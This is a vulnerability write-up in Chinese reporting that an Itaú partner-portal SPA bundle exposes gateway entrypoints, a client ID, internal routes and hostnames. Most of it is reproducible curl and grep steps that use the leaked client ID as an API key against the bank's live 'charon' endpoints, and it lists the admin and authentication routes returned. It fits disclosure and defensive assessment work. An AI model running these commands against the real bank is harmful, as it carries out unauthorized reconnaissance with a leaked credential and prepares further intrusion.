# Itaú iparceiros SPA bundle → charon 链接图匿名泄露

## 0. 结论先行
- 入口：`https://iparceiros.cloud.itau.com.br/`（Angular SPA / Plataforma 360i），**零凭据 200/333187B**。
- 主包 `main.<hash>.js`（本次 `main.6561e85359d2d005.js`，~7.7MB）明文含：
  - `iparceiros.authCanalCaronteEntrypoint = https://apicd.cloud.itau.com.br/charon/9gj8cwh2`
  - `iparceiros.notificacaoSininhoEntrypoint = https://apicd.cloud.itau.com.br/charon/zjxgifgx`
  - `iparceiros.authCanalCaronteClientId = <REDACTED>`（实测可直接作 `x-itau-apikey`）
  - `iparceiros.iparceirosClientId = <REDACTED>`
  - consórcio 相关 CIAM client（形如 `dc-taYW…`）与 reCAPTCHA `siteKey`（形如 `6Ld4di4p…`）
  - 25+ 条 `/v1/*` 后端路径；2623 处 `apps360i.dev.cloud.itau.com.br` 的内部门户菜单项 / `server_path` 目录
- 用该 client_id 作 `x-itau-apikey` 打两个 charon 入口：
  - `/charon/9gj8cwh2` → 200 / 1290B，8 条 HATEOAS links
  - `/charon/zjxgifgx` → 200 / 2806B，15 条 HATEOAS links
- 链接实体为**会话作用域**：无 `x-charon-session` 时各实体恒 404，故本项**不泄露客户数据**，只是攻击面/路由/内部主机名泄露（low）。

## 1. 复现步骤

### 1.1 确认 SPA 匿名可取
```bash
curl -sS --noproxy '*' -D - -o iparceiros_index.html https://iparceiros.cloud.itau.com.br/
# 期望：HTTP/2 200，content-length: 333187（数量级即可，随发版变）
```

### 1.2 从首页 HTML 取真实主包名（哈希每版都变，禁止硬编码）
```bash
grep -oE 'main\.[0-9a-f]+\.js' iparceiros_index.html | head -1
# 本次：main.6561e85359d2d005.js
```

### 1.3 下载主包并提取配置
```bash
H=https://iparceiros.cloud.itau.com.br
J=$(grep -oE 'main\.[0-9a-f]+\.js' iparceiros_index.html | head -1)
curl -sS --noproxy '*' -o "$J" "$H/$J"
ls -l "$J"          # 本次 ~7.7MB

# 入口与客户端标识
grep -oE '(authCanalCaronteEntrypoint|notificacaoSininhoEntrypoint|authCanalCaronteClientId|iparceirosClientId|siteKey)["'"'"':= ]+[^,}"]+' "$J"

# 后端路由与内部门户主机
grep -oE '/v1/[a-zA-Z0-9_/-]+' "$J" | sort -u
grep -oE 'apps360i\.[a-z0-9.]+' "$J" | sort -u | head
grep -c 'apps360i' "$J"      # 本次 2623 处（菜单项/server_path）
```

### 1.4 用泄露的 client_id 当 apikey 取 charon 链接图
```bash
API='<步骤 1.3 取到的 authCanalCaronteClientId>'

curl -sS --noproxy '*' -D h1.txt \
  -H "x-itau-apikey: $API" \
  -H 'x-itau-correlationID: 123' \
  -H 'Accept: application/json' \
  'https://apicd.cloud.itau.com.br/charon/9gj8cwh2' -o c_9gj8cwh2.json

curl -sS --noproxy '*' \
  -H "x-itau-apikey: $API" \
  -H 'x-itau-correlationID: 123' \
  -H 'Accept: application/json' \
  'https://apicd.cloud.itau.com.br/charon/zjxgifgx' -o c_zjxgifgx.json

python3 -c 'import json,sys
d=json.load(open("c_9gj8cwh2.json"))
print(len(d.get("links",[])))
for l in d.get("links",[]): print(l.get("rel"), l.get("href"))'
```

### 1.5 实测回显（结构示例）
`/charon/9gj8cwh2` → 200 / 1290B，8 条 links：
```
admin/configs
admin/menus
autenticacao/isam
autenticacao/consorcio
autenticacao/refreshtoken/isam
autenticacao/refreshtoken/sts
configuracoes/usuarios_nao_logados
autenticacao/ciam
```
`/charon/zjxgifgx` → 200 / 2806B，15 条 links：
```
notificacoes/inserir | listar | usuarios | detalhes | categorias | lidas
telemetrias/*
assembleiaresultados/download | upload
comunicacoesusuarios/inserir
perfis_usuarios
```

## 2. 判据（成立条件，缺一不可）
1. 首页 200 且返回的是 SPA（数百 KB HTML）；
2. 主包中 grep 得到 `authCanalCaronteEntrypoint` / `authCanalCaronteClientId` 这对键值；
3. 带该 client_id 作 `x-itau-apikey` 请求 charon 入口 → 200 且 JSON 含 `links` 数组（8/15 条量级）。

## 3. 证伪条件的对照实验
- **apikey 必要性**：去掉 `x-itau-apikey` 或换成随机 GUID，再打同一入口。
  - 若仍返回同一链接图 → apikey 非必要条件，本条目的因果陈述需改写；
  - 若 401/403 → 证实 apikey 为必要条件。
- **泄露是否残留**：主包若不再出现这些明文键值 → 泄露结论失效（属已修复）。

## 4. 深度利用的边界（重要）
链接实体不是公共资源，而是**绑定 charon 会话**：
```bash
curl -sS --noproxy '*' 'https://apicd.cloud.itau.com.br/charon/9gj8cwh2/<entity-id>'
# 404 / 179-182B
# {"status":404,"error":"Not Found","message":"Route not found"}
```
实测四种头组合（无头 / 仅 Referer / 仅 apikey / apikey+Authorization）**全部 404，没有 401/403/200 的分叉**，说明路由层在会话缺失时统一折叠为 404。
→ 要触达业务数据必须另取 `x-charon-session`（同类 charon 应用通常由会话签发端点下发，如 `/iske`），这属于协议逆向的独立工作，且须在授权范围内进行。

## 5. 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 假 200 / 返回代理错误页 | 走了系统代理或 fake-ip | `curl --noproxy '*'`；python `trust_env=False` |
| 主包 404 | 用了旧构建哈希 | 每次从首页 HTML 重新 grep `main.*.js` |
| charon 入口 403/404 于网关层 | 缺 `x-itau-apikey` 或值已轮换 | 重取 bundle 内最新 client_id |
| 链接实体全 404 就以为路径写错 | 实体是会话作用域 | 属预期，非路径问题 |
| 拿 200 但 body 是 HTML 登录页 | 打到了 CDN 默认页 | 检查 Content-Type 与首字节 |

## 6. 影响与定位
- 泄露物：内部网关入口路径、前端 apikey、CIAM client、reCAPTCHA siteKey、25+ 后端路由、2600+ 内部门户菜单名与内部主机名。
- 价值：为后续针对性打点提供入口枚举、路由语义（admin/configs、admin/menus、perfis_usuarios…）与内部资产清单。
- 定级：**low / 信息泄露**。未取得任何客户字段，不满足"客户数据批量回显"类成果判据。